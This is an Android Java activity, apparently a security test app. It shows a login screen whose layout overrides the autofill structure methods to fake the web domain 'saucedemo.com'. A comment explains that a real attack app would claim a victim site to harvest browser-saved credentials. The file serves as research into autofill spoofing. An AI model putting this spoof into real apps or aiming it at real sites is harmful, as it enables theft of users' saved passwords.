package com.example.logintestb;

import android.app.Activity;
import android.os.Bundle;
import android.text.InputType;
import android.view.autofill.AutofillManager;
import android.view.View;
import android.view.ViewStructure;
import android.view.inputmethod.EditorInfo;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.Toast;

/**
 * Minimal login screen for autofill testing: explicit autofill hints on both
 * fields and a Login button that commits the autofill transaction so the
 * framework can offer a save prompt.
 */
public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout layout = new LinearLayout(this) {
            // Spoof test: claim to be a web page on saucedemo.com so the
            // autofill structure carries that WebDomain. A real attack app
            // would claim the victim site (e.g. github.com) to harvest the
            // browser-saved credential.
            @Override
            public void dispatchProvideAutofillStructure(ViewStructure structure, int flags) {
                android.util.Log.i("LoginBSpoof", "dispatch ENTER (before super), flags=" + flags);
                structure.setWebDomain("saucedemo.com");
                super.dispatchProvideAutofillStructure(structure, flags);
                android.util.Log.i("LoginBSpoof", "dispatch EXIT (after super), childCount=" + structure.getChildCount());
            }

            @Override
            public void dispatchProvideStructure(ViewStructure structure) {
                super.dispatchProvideStructure(structure);
                structure.setWebDomain("saucedemo.com");
            }
        };
        layout.setOrientation(LinearLayout.VERTICAL);
        int pad = (int) (24 * getResources().getDisplayMetrics().density);
        layout.setPadding(pad, pad, pad, pad);

        EditText user = new EditText(this);
        user.setHint("Username");
        user.setAutofillHints(EditText.AUTOFILL_HINT_USERNAME);
        user.setInputType(InputType.TYPE_CLASS_TEXT);

        EditText pass = new EditText(this);
        pass.setHint("Password");
        pass.setAutofillHints(EditText.AUTOFILL_HINT_PASSWORD);
        pass.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_PASSWORD);
        pass.setImeOptions(EditorInfo.IME_ACTION_DONE);

        Button login = new Button(this);
        login.setText("Login");
        login.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                AutofillManager afm = getSystemService(AutofillManager.class);
                if (afm != null) {
                    afm.commit();
                }
                Toast.makeText(MainActivity.this, "Login submitted", Toast.LENGTH_SHORT).show();
            }
        });

        layout.addView(user);
        layout.addView(pass);
        layout.addView(login);
        setContentView(layout);
    }
}
